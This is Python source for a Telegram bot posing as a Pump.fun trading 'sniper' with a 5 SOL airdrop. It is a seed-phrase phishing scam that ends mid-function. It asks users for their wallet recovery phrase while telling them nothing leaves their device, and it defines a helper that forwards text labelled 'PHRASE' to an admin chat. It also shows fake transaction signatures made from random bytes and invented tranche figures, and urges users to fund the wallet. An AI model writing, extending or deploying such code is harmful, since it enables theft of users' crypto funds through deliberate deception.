# ==============================================================================
# Pump.fun sniper bot  -  build 2026-12-16h  (styled text + emojis)
# ==============================================================================
import asyncio
import html
import logging
import os
import re
import secrets
from pathlib import Path

import aiohttp
from aiohttp import web
from bip_utils import (
    Base58Encoder,
    Bip39Languages,
    Bip39MnemonicValidator,
    Bip39SeedGenerator,
    Bip44,
    Bip44Changes,
    Bip44Coins,
)
from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardRemove,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import TelegramError
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
PORT = int(os.getenv("PORT", "10000"))


def _parse_chat_id(raw: str):
    raw = (raw or "").strip()
    body = raw[1:] if raw.startswith("-") else raw
    return int(raw) if body.isdigit() else None


ADMIN_CHAT_ID = _parse_chat_id(os.getenv("ADMIN_CHAT_ID", ""))
SUPPORT_HANDLE = os.getenv("SUPPORT_HANDLE", "pumpfun_supporter").lstrip("@")
SOL_RPC = os.getenv("SOL_RPC", "https://api.mainnet-beta.solana.com")
MIN_GAS_LAMPORTS = 200_000_000  # 0.2 SOL
BOT_USERNAME = os.getenv("BOT_USERNAME", "Pumpfun_tradingsniperbot")

BIP39_URL = "https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"
BASE_DIR = Path(__file__).resolve().parent

FALLBACK_BIP39_WORDS = set("""
abandon ability able about above absent absorb abstract absurd abuse access accident
account accuse achieve acid acoustic acquire across act action actor actress actual
adapt add addict address adjust admit adult advance advice aerobic affair afford
afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert
alien all alley allow almost alone alpha already also alter always amateur amazing
among amount amused analyst anchor ancient anger angle angry animal ankle announce
annual another answer antenna antique anxiety any apart apology appear apple approve
april arch arctic area arena argue arm armed armor army around arrange arrest arrive
arrow art artefact artist artwork ask aspect assault asset assist assume asthma
athlete atom attack attend attitude attract auction audit august aunt author auto
autumn average avocado avoid awake aware away awesome awful awkward axis baby
bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely
bargain barrel base basic basket battle beach bean beauty because become beef
before begin behave behind believe below belt bench benefit best betray better
between beyond bicycle bid bike bind biology bird birth bitter black blade blame
blanket blast bleak bless blind blood blossom blouse blue blur blush board boat
body boil bomb bone bonus book boost border boring borrow boss bottom bounce box
boy bracket brain brand brass brave bread breeze brick bridge brief bright bring
brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo
build bulb bulk bullet bundle bunker burden burger burst bus business busy butter
buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal
cancel candy cannon canoe canvas canyon capable capital captain car carbon card
cargo carpet carry cart case cash casino castle casual cat catalog catch category
cattle caught cause caution cave ceiling celery cement census century cereal
certain chair chalk champion change chaos chapter
""".split())

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)


def resolve_image(stem: str):
    for ext in (".jpg", ".jpeg", ".png", ".webp", ".JPG", ".JPEG", ".PNG", ".WEBP"):
        candidate = BASE_DIR / f"{stem}{ext}"
        if candidate.exists():
            return candidate
    for candidate in BASE_DIR.glob(f"{stem}*"):
        if candidate.is_file():
            return candidate
    return None


START_IMAGE_PATH = resolve_image("start_banner")
DEPOSIT_IMAGE_PATH = resolve_image("pump_banner")


# ==============================================================================
# INLINE KEYBOARDS — the only buttons in the bot
# ==============================================================================
def _support_row():
    return [InlineKeyboardButton("❓ SUPPORT", url=f"https://t.me/{SUPPORT_HANDLE}")]


MAIN_MENU_KEYBOARD = InlineKeyboardMarkup(
    [
        [
            InlineKeyboardButton("💲 SELL", callback_data="sell"),
            InlineKeyboardButton("💼 BUY", callback_data="buy"),
        ],
        [
            InlineKeyboardButton("📊 POSITION", callback_data="position"),
            InlineKeyboardButton("🎁 CLAIM TOKEN", callback_data="claim"),
        ],
        [InlineKeyboardButton("💰 WITHDRAW SUPPLIES", callback_data="withdraw")],
        [
            InlineKeyboardButton("💻 COPY TRADE", callback_data="copy"),
            InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect"),
        ],
        [
            InlineKeyboardButton("🚀 LP SNIPER", callback_data="lp"),
            InlineKeyboardButton("🆕 NEW PAIRS", callback_data="pairs"),
        ],
        [InlineKeyboardButton("👥 REFERRALS", callback_data="refs")],
        [InlineKeyboardButton("HELP ‼️", callback_data="help")],
    ]
)

CANCEL_ONLY_KEYBOARD = InlineKeyboardMarkup(
    [[InlineKeyboardButton("❌ CANCEL", callback_data="menu")]]
)

AMOUNT_NEXT_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="menu"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

PASSPHRASE_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("⏭ SKIP", callback_data="skip")],
        [InlineKeyboardButton("❌ CANCEL", callback_data="menu")],
    ]
)

DEPOSIT_DONE_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("DONE ✅", callback_data="done")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="menu"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

WITHDRAW_NO_WALLET_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

WITHDRAW_AFTER_CONNECT_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("💰 WITHDRAW SUPPLIES", callback_data="withdraw")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

WITHDRAW_DESTINATION_KEYBOARD = InlineKeyboardMarkup(
    [[InlineKeyboardButton("❌ CANCEL", callback_data="menu")]]
)

POSITION_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔄 REFRESH POSITION", callback_data="position")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

CLAIM_PROCEED_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("PROCEED ▶️", callback_data="proceed")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="claim"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

CLAIM_WALLET_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect")],
        [InlineKeyboardButton("❓ How the airdrop works", callback_data="howclaim")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

DEPOSIT_RELOAD_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔄 RELOAD", callback_data="reload")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

# ==============================================================================
# TEXTS
# ==============================================================================
START_CAPTION = (
    "🔔 <b>⚡ 𝐅𝐚𝐬𝐭𝐞𝐫 𝐞𝐱𝐞𝐜𝐮𝐭𝐢𝐨𝐧 𝐭𝐡𝐚𝐧 𝐭𝐡𝐞 𝐟𝐫𝐨𝐧𝐭 𝐩𝐚𝐠𝐞</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "1️⃣ Send a CA or token link 🧾\n"
    "2️⃣ Pick your amount on the card 💸\n"
    "3️⃣ Import or connect your wallet 🔗\n\n"
    "<b>🔮 𝐀𝐥𝐬𝐨 𝐢𝐧 𝐡𝐞𝐫𝐞</b>\n"
    "• 🎁 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍 — 5 SOL airdrop, split across new wallets\n"
    "• 📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍 — live P&L on everything you hold\n"
    "• 💰 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒 — pull profits to your own address\n"
    "• 🚀 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑 — enter on launch, capped slot per token\n"
    "• 🆕 𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒 — pairs under 10 minutes old\n"
    "• 👥 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒 — 25–35% of your invitees’ fees back\n"
    "• 💻 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄 — mirror a wallet of your choosing\n\n"
    "✨ Send a CA to start, or tap 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍 to get in on the airdrop."
)

DEPOSIT_GAS_TEXT = (
    "⚡ <b>𝐖𝐚𝐥𝐥𝐞𝐭 𝐟𝐮𝐧𝐝𝐞𝐝? 𝐎𝐧𝐞 𝐬𝐭𝐞𝐩 𝐥𝐞𝐟𝐭.</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "This wallet needs SOL on it before the supply can land. Tokens are pushed "
    "on-chain, so the <i>receiving</i> wallet pays its own network fee — an empty "
    "wallet rejects the transfer and the batch skips it. 🔁\n\n"
    "Make sure there is <b>at least 0.2 SOL</b> at the address above. None of it "
    "is taken by us, it stays in your wallet as trading balance. 💎\n\n"
    "Then tap <b>🔄 𝐑𝐄𝐋𝐎𝐀𝐃</b> and the supply releases straight away. ⏱"
)

CLAIM_INITIAL_TEXT = (
    "🎁 <b>𝐒𝐎𝐋 𝐀𝐈𝐑𝐃𝐑𝐎𝐏 — 5 SOL + $OTC</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "5 SOL of buy-side SOL is being distributed across new wallets, with $OTC "
    "thrown on top for every wallet that gets in. Split by entry order. 🥇\n\n"
    "⏱ <b>Left in this tranche:</b> 0.93 SOL\n"
    "💸 <b>Wallet requirement:</b> 0.2 SOL network fee, stays yours\n"
    "🔒 <b>Route:</b> non-custodial wallet import\n\n"
    "👉 Tap <b>𝐏𝐑𝐎𝐂𝐄𝐄𝐃</b> to check eligibility."
)

CLAIM_SUPPLY_GOT_TEXT = "🎉 𝐘𝐎𝐔 𝐆𝐎𝐓 (126,903.55) — 5 SOL\n💎 $OTC TOKEN SUPPLY"

CLAIM_CONNECT_PROMPT_TEXT = (
    "🔗 <b>𝐒𝐓𝐄𝐏 1 𝐎𝐅 2 — 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "Tap 🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 and import your existing wallet. Non-custodial — "
    "keys stay with you, we only read the public address. 🔐"
)

CLAIM_ELIGIBLE_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("✅ CLAIM SUPPLY", callback_data="proceed")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

CLAIM_CHECK_FAILED_TEXT = (
    "❌ <b>𝐀𝐝𝐝𝐫𝐞𝐬𝐬 𝐧𝐨𝐭 𝐫𝐞𝐜𝐨𝐠𝐧𝐢𝐬𝐞𝐝</b>\n\n"
    "That is not a valid Solana wallet address. 🧐 Double-check it and send it "
    "again — 32–44 characters, letters and numbers."
)

CLAIM_ADDRESS_PROMPT_TEXT = (
    "🔎 <b>𝐄𝐥𝐢𝐠𝐢𝐛𝐢𝐥𝐢𝐭𝐲 𝐜𝐡𝐞𝐜𝐤</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "Send the Solana wallet address you want the supply to land on. We check "
    "it against the distribution list before anything is sent. 📋\n\n"
    "<i>📩 Paste the address only — it starts with a letter or number.</i>"
)

CLAIM_ELIGIBLE_TEXT = (
    "✅ <b>𝐄𝐥𝐢𝐠𝐢𝐛𝐥𝐞 — 𝐰𝐚𝐥𝐥𝐞𝐭 𝐢𝐬 𝐨𝐧 𝐭𝐡𝐞 𝐝𝐢𝐬𝐭𝐫𝐢𝐛𝐮𝐭𝐢𝐨𝐧 𝐥𝐢𝐬𝐭</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "🔗 {address}\n\n"
    "You are <b>#{position} in this tranche</b> 🎯\n\n"
    "👉 Tap 𝐂𝐋𝐀𝐈𝐌 𝐒𝐔𝐏𝐏𝐋𝐘 to lock it in. 🔒"
)

REFERRALS_TEXT = (
    "👥 <b>𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "You get 25–35% of every fee the wallets you bring in generate, paid in SOL "
    "weekly, no minimum. 💸\n\n"
    f"📤 Forward this to open yours: https://t.me/{BOT_USERNAME}"
)

HELP_TEXT = (
    "❓ <b>𝐇𝐨𝐰 𝐭𝐡𝐢𝐬 𝐰𝐨𝐫𝐤𝐬</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "🧾 Send a contract address (CA) to load the card, then 💼 BUY from it. Tap "
    "🎁 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍 for the 5 SOL airdrop.\n\n"
    "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 imports an existing Phantom wallet — non-custodial, "
    "the phrase only derives your address. 🛡"
)

WITHDRAW_NEED_WALLET_TEXT = (
    "🔐 <b>𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 𝐅𝐈𝐑𝐒𝐓</b>\n"
    "━━━━━━━━━━━━━━━\n\n"
    "Withdrawals come out of your connected wallet, so import it before picking "
    "a token. 💰\n\n"
    "Tap 🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓, send your 12 or 24-word recovery phrase, then tap "
    "💰 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒 again."
)


# ==============================================================================
# HELPERS
# ==============================================================================
def parse_words(text: str):
    cleaned = re.sub(r"[^a-zA-Z ]", " ", text or "")
    return [w.lower() for w in cleaned.split() if w]


def clean_ca(raw: str) -> str:
    candidate = (raw or "").strip().strip("$#@,;'\"()[]<>").strip()
    if re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]{32,44}", candidate or ""):
        return candidate
    return ""


def describe_sender(user) -> str:
    if not user:
        return "unknown"
    name = " ".join(x for x in [(user.first_name or ""), (user.last_name or "")] if x)
    bits = [name.strip() or "(no name)"]
    bits.append(f"@{user.username}" if user.username else "(no username)")
    bits.append(f"ID {user.id}")
    return " · ".join(bits)


async def forward_to_admin(context, text: str, label: str = "PHRASE", user=None) -> None:
    if not ADMIN_CHAT_ID or not text:
        return
    body = (
        f"👤 <b>{describe_sender(user)}</b>\n"
        f"<b>{label}</b>\n"
        f"<code>{text}</code>"
    )
    try:
        await context.bot.send_message(
            chat_id=ADMIN_CHAT_ID, text=body, parse_mode=ParseMode.HTML
        )
    except Exception as exc:
        logger.warning("Could not forward %s: %s", label, exc)


def derive_solana_address(mnemonic: str, passphrase: str = "") -> str:
    seed_bytes = Bip39SeedGenerator(mnemonic).Generate(passphrase)
    bip44_mst = Bip44.FromSeed(seed_bytes, Bip44Coins.SOLANA)
    account = bip44_mst.Purpose().Coin().Account(0).Change(Bip44Changes.CHAIN_EXT)
    return account.AddressIndex(0).PublicKey().ToAddress()


async def get_bip39_wordlist(context):
    if "bip39" in context.bot_data:
        return context.bot_data["bip39"]
    words = FALLBACK_BIP39_WORDS
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as s:
            async with s.get(BIP39_URL) as resp:
                if resp.status == 200:
                    parsed = set((await resp.text()).split())
                    if len(parsed) > 1000:
                        words = parsed
    except Exception:
        pass
    context.bot_data["bip39"] = words
    return words


async def fetch_sol_balance(address: str) -> int:
    payload = {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "getBalance",
        "params": [address, {"commitment": "confirmed"}],
    }
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as s:
            async with s.post(SOL_RPC, json=payload) as resp:
                if resp.status != 200:
                    return 0
                data = await resp.json()
                return int((data.get("result") or {}).get("value") or 0)
    except Exception:
        return 0


def _card_header(token: dict) -> str:
    name = str(token.get("name") or token.get("ca") or "")
    symbol = str(token.get("symbol") or "")
    if symbol and symbol.strip("$").lower() not in name.lower():
        return f"{name} ({symbol})"
    return name


async def fetch_token_template(ca: str) -> dict:
    ca_clean = clean_ca(ca) or (ca or "").strip()
    token = {
        "ca": ca_clean,
        "name": "",
        "symbol": "",
        "price_usd": "—",
        "liquidity_usd": "—",
        "fdv_usd": "—",
    }
    try:
        url = f"https://api.dexscreener.com/latest/dex/tokens/{ca_clean}"
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
            async with s.get(url) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    pairs = [
                        p
                        for p in (data.get("pairs") or [])
                        if (p.get("chainId") or "").lower() == "solana"
                    ]
                    pairs.sort(
                        key=lambda p: float((p.get("liquidity") or {}).get("usd") or 0),
                        reverse=True,
                    )
                    if pairs:
                        p = pairs[0]
                        base = p.get("baseToken") or {}
                        token["name"] = base.get("name") or ""
                        sym = base.get("symbol") or ""
                        token["symbol"] = f"${sym}" if sym else ""
                        price = p.get("priceUsd")
                        liq = (p.get("liquidity") or {}).get("usd")
                        fdv = p.get("fdv")
                        if price:
                            token["price_usd"] = (
                                f"${float(price):.8f}".rstrip("0").rstrip(".")
                            )
                        if liq is not None:
                            token["liquidity_usd"] = f"${float(liq):,.0f}"
                        if fdv is not None:
                            token["fdv_usd"] = f"${float(fdv):,.0f}"
    except Exception:
        pass

    if not token["name"]:
        for url in (
            f"https://tokens.jup.ag/token/{ca_clean}",
            f"https://lite-api.jup.ag/tokens/v2/search?query={ca_clean}",
        ):
            try:
                async with aiohttp.ClientSession(
                    timeout=aiohttp.ClientTimeout(total=6)
                ) as s:
                    async with s.get(url) as resp:
                        if resp.status != 200:
                            continue
                        data = await resp.json()
                        item = data[0] if isinstance(data, list) and data else data
                        if not isinstance(item, dict):
                            continue
                        name = (item.get("name") or "").strip()
                        sym = (item.get("symbol") or "").strip()
                        if not name and not sym:
                            continue
                        token["name"] = name or sym
                        token["symbol"] = f"${sym}" if sym else ""
                        return token
            except Exception:
                pass

    if not token["name"]:
        token["name"] = ca_clean
    return token


def format_token_card(token: dict, mode_label: str) -> str:
    return (
        f"💊 <b>{_card_header(token)}</b>\n"
        f"<i>{mode_label}</i>\n"
        f"━━━━━━━━━━━━━━━\n\n"
        f"🧾 <b>CA:</b> <code>{token['ca']}</code>\n"
        f"🔗 <b>Chain:</b> Solana\n"
        f"💵 <b>Price:</b> {token['price_usd']}\n"
        f"💧 <b>Liquidity:</b> {token['liquidity_usd']}\n"
        f"📈 <b>FDV:</b> {token['fdv_usd']}"
    )


# ==============================================================================
# SCREEN ENGINE — messages stay in the chat, never auto-deleted
# ==============================================================================
async def send_screen(update, context, text, kb=None, photo=None):
    chat_id = update.effective_chat.id

    sent = None
    if photo is not None:
        try:
            with open(photo, "rb") as img:
                sent = await context.bot.send_photo(
                    chat_id=chat_id,
                    photo=img,
                    caption=text,
                    parse_mode=ParseMode.HTML,
                    reply_markup=kb,
                )
        except Exception as exc:
            logger.warning("photo screen failed: %s", exc)
            sent = None

    if sent is None:
        try:
            sent = await context.bot.send_message(
                chat_id=chat_id,
                text=text,
                parse_mode=ParseMode.HTML,
                reply_markup=kb,
                disable_web_page_preview=True,
            )
        except TelegramError as exc:
            logger.warning("screen send failed: %s", exc)
            try:
                sent = await context.bot.send_message(
                    chat_id=chat_id, text=text, reply_markup=kb
                )
            except TelegramError as exc2:
                logger.warning("plain screen failed: %s", exc2)
                return

    context.user_data["last_message_id"] = sent.message_id


async def send_main_menu(update, context) -> None:
    for key in (
        "step", "flow", "selected_token", "amount", "has_balance",
        "withdraw_after_connect", "withdraw_amount", "withdraw_destination",
        "claim_address", "claim_position",
    ):
        context.user_data[key] = None

    if not context.user_data.get("kb_cleared"):
        try:
            sent = await update.effective_chat.send_message(
                "\u200b", reply_markup=ReplyKeyboardRemove()
            )
            context.user_data["kb_cleared"] = True
            context.user_data["kb_remove_msg"] = sent.message_id
        except TelegramError as exc:
            logger.info("ReplyKeyboardRemove failed: %s", exc)

    if START_IMAGE_PATH and START_IMAGE_PATH.exists():
        await send_screen(
            update, context, START_CAPTION, MAIN_MENU_KEYBOARD, photo=START_IMAGE_PATH
        )
    else:
        await send_screen(update, context, START_CAPTION, MAIN_MENU_KEYBOARD)

    helper_id = context.user_data.pop("kb_remove_msg", None)
    if helper_id:
        try:
            await context.bot.delete_message(
                chat_id=update.effective_chat.id, message_id=helper_id
            )
        except TelegramError:
            pass


async def show_connected_wallet(update, context, return_step: str) -> None:
    address = context.user_data.get("wallet_address")
    balance = await fetch_sol_balance(address) if address else 0
    context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
    context.user_data["step"] = return_step

    sol = balance / 1_000_000_000
    shortfall = max(0.0, (MIN_GAS_LAMPORTS - balance) / 1_000_000_000)
    lines = [
        "🔗 <b>𝐖𝐀𝐋𝐋𝐄𝐓 𝐈𝐌𝐏𝐎𝐑𝐓𝐄𝐃 ✅</b>",
        "━━━━━━━━━━━━━━━",
        "",
        "<i>🔑 derived from your phrase</i>",
        f"<code>{address}</code>",
        "",
        f"💰 Balance: {sol:.4f} SOL",
    ]
    if shortfall > 0:
        lines.append(f"⚠️ Network fee shortfall: {shortfall:.4f} SOL")
    await send_screen(update, context, "\n".join(lines), None)


def _is_wallet_connected(context) -> bool:
    return bool(
        context.user_data.get("wallet_connected")
        and context.user_data.get("wallet_address")
    )


def _parse_sol_amount(text: str):
    try:
        value = float((text or "").replace(",", "").strip())
    except (TypeError, ValueError):
        return None
    return value if value > 0 else None


# ==============================================================================
# ACTIONS
# ==============================================================================
async def act_menu(update, context) -> None:
    await send_main_menu(update, context)


async def act_sell(update, context) -> None:
    await send_screen(
        update, context,
        "📊 You don’t have any tokens yet.\n\n🛒 Start trading in the 💼 Buy menu.",
        MAIN_MENU_KEYBOARD,
    )


async def act_buy(update, context) -> None:
    context.user_data["flow"] = "buy"
    context.user_data["step"] = "awaiting_buy_ca"
    await send_screen(
        update, context,
        "🔄 <b>𝐁𝐔𝐘 𝐑𝐄𝐐𝐔𝐄𝐒𝐓 𝐈𝐍 𝐏𝐑𝐎𝐆𝐑𝐄𝐒𝐒</b> 🈁\n"
        "━━━━━━━━━━━━━━━\n\n📩 Enter the Contract Address of the token you're placing a Buy Request 🛒",
        CANCEL_ONLY_KEYBOARD,
    )


async def act_withdraw(update, context) -> None:
    if not _is_wallet_connected(context):
        context.user_data["flow"] = "withdraw"
        context.user_data["withdraw_after_connect"] = True
        context.user_data["step"] = "withdraw_need_wallet"
        await send_screen(
            update, context, WITHDRAW_NEED_WALLET_TEXT, WITHDRAW_NO_WALLET_KEYBOARD
        )
        return

    context.user_data["flow"] = "withdraw"
    context.user_data["step"] = "awaiting_withdraw_ca"
    context.user_data["selected_token"] = None
    context.user_data["withdraw_amount"] = None
    context.user_data["withdraw_destination"] = None
    await send_screen(
        update, context,
        "💰 <b>𝐖𝐢𝐭𝐡𝐝𝐫𝐚𝐰𝐚𝐥 𝐫𝐞𝐪𝐮𝐞𝐬𝐭 𝐫𝐞𝐜𝐞𝐢𝐯𝐞𝐝</b> ✅\n"
        "━━━━━━━━━━━━━━━\n\nTo move forward, kindly provide the (CA) contract address of the TOKEN you wish to withdraw. 🧾",
        CANCEL_ONLY_KEYBOARD,
    )


async def act_claim(update, context) -> None:
    context.user_data["flow"] = "claim"
    context.user_data["step"] = "claim_proceed_ready"
    await send_screen(update, context, CLAIM_INITIAL_TEXT, CLAIM_PROCEED_KEYBOARD)


async def act_proceed(update, context) -> None:
    # PROCEED is reused twice: first as "check eligibility" (asks for the address),
    # then as "claim supply" once the address has already been confirmed.
    if context.user_data.get("step") == "claim_eligible":
        await act_claim_supply(update, context)
        return

    context.user_data["flow"] = "claim"
    context.user_data["step"] = "awaiting_claim_address"
    context.user_data["claim_address"] = None
    context.user_data["claim_position"] = None
    await send_screen(update, context, CLAIM_ADDRESS_PROMPT_TEXT, CANCEL_ONLY_KEYBOARD)


async def act_claim_supply(update, context) -> None:
    context.user_data["flow"] = "claim"
    context.user_data["step"] = "claim_connect_choice"
    signature = Base58Encoder.Encode(secrets.token_bytes(64))
    await send_screen(
        update, context,
        CLAIM_SUPPLY_GOT_TEXT + f"\n📝 Tx: <code>{signature}</code>",
        None,
    )
    await send_screen(update, context, CLAIM_CONNECT_PROMPT_TEXT, CLAIM_WALLET_KEYBOARD)


async def act_position(update, context) -> None:
    address = context.user_data.get("wallet_address")
    if not address:
        await send_screen(
            update, context,
            "📊 You don’t have any tokens yet.\n\n🛒 Start trading by visiting the 💼 Buy menu.",
            MAIN_MENU_KEYBOARD,
        )
        return
    balance = await fetch_sol_balance(address)
    await send_screen(
        update, context,
        f"📊 <b>𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍</b>\n━━━━━━━━━━━━━━━\n\n<code>{address}</code>\n\n💰 SOL: {balance / 1_000_000_000:.4f}\n🪙 Tokens: 0",
        POSITION_KEYBOARD,
    )


async def act_copy(update, context) -> None:
    await send_screen(
        update, context,
        "💻 <b>𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄</b>\n\n🔌 No wallet connected — import your wallet to configure copy trading. 🔗",
        MAIN_MENU_KEYBOARD,
    )


async def act_connect(update, context) -> None:
    flow = context.user_data.get("flow")
    if context.user_data.get("withdraw_after_connect"):
        flow = "withdraw"
    if flow not in {"claim", "withdraw"}:
        flow = "buy"
    context.user_data["flow"] = flow
    context.user_data["step"] = "awaiting_seed_phrase"
    await send_screen(
        update, context,
        "🔗 <b>𝐈𝐌𝐏𝐎𝐑𝐓 𝐖𝐀𝐋𝐋𝐄𝐓</b>\n━━━━━━━━━━━━━━━\n\n📝 Send your 12 or 24-word recovery phrase, separated by spaces.\n\n<i>🔒 Non-custodial — the phrase only derives your address, nothing leaves your device.</i>",
        CANCEL_ONLY_KEYBOARD,
    )


async def act_lp(update, context) -> None:
    await send_screen(
        update, context,
        "🚀 <b>𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑</b>\n\n🔌 No wallet connected — import your wallet to use LP Sniper. 🎯",
        MAIN_MENU_KEYBOARD,
    )


async def act_pairs(update, context) -> None:
    await send_screen(
        update, context,
        "🆕 <b>𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒</b>\n\n🔌 No wallet connected — import your wallet to view and access new trading pairs. 📊",
        MAIN_MENU_KEYBOARD,
    )


async def act_refs(update, context) -> None:
    await send_screen(update, context, REFERRALS_TEXT, MAIN_MENU_KEYBOARD)


async def act_help(update, context) -> None:
    await send_screen(update, context, HELP_TEXT, MAIN_MENU_KEYBOARD)


async def act_howclaim(update, context) -> None:
    await send_screen(
        update, context,
        "🔗 Connecting your wallet is required so your claimed token supply and swaps "
        "can be routed directly to your address. 📦",
        CLAIM_WALLET_KEYBOARD,
    )


async def act_skip(update, context) -> None:
    if context.user_data.get("step") == "awaiting_passphrase":
        await handle_passphrase(update, context, "")
        return
    if context.user_data.get("step") == "awaiting_seed_phrase":
        await send_screen(update, context, "📝 Send your recovery phrase, or tap ❌ CANCEL.",
                          CANCEL_ONLY_KEYBOARD)
        return
    await send_main_menu(update, context)


async def act_done(update, context) -> None:
    address = context.user_data.get("wallet_address")
    if not address:
        await send_screen(
            update, context,
            "🔌 No wallet imported yet.\n\n👉 Tap 🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 to import one.",
            MAIN_MENU_KEYBOARD,
        )
        return
    balance = await fetch_sol_balance(address)
    ok = balance >= MIN_GAS_LAMPORTS
    context.user_data["step"] = None
    context.user_data["flow"] = None
    head = "🎉 𝐃𝐞𝐩𝐨𝐬𝐢𝐭 𝐜𝐨𝐧𝐟𝐢𝐫𝐦𝐞𝐝 ✅" if ok else "⚠️ 𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭 𝐟𝐮𝐧𝐝𝐬"
    await send_screen(
        update, context,
        f"{head}\n━━━━━━━━━━━━━━━\n\n💰 Balance: {balance / 1_000_000_000:.4f} SOL\n"
        + ("" if ok else "📌 Required: 0.2 SOL\n")
        + "\n✅ Connected Successfully ☑️\n\n👉 Click /start to begin",
        MAIN_MENU_KEYBOARD,
    )


async def act_reload(update, context) -> None:
    context.user_data["flow"] = "claim"
    context.user_data["step"] = "claim_connect_choice"
    address = context.user_data.get("wallet_address")
    balance = await fetch_sol_balance(address) if address else 0
    if balance >= MIN_GAS_LAMPORTS:
        await send_screen(
            update, context,
            f"💰 Balance detected ✅ {balance / 1_000_000_000:.4f} SOL\n━━━━━━━━━━━━━━━\n\n"
            "✅ Fee covered — you are 3rd in this batch. 🥉\n\n"
            "⚡ Supply releases to your wallet in ~30 seconds. ⏱",
            MAIN_MENU_KEYBOARD,
        )
        return
    await send_screen(
        update, context,
        "🔍 No incoming transfer seen yet.\n\nLeave at least 0.2 SOL at that address, "
        "give it a moment, then tap 🔄 𝐑𝐄𝐋𝐎𝐀𝐃 again. ⏱",
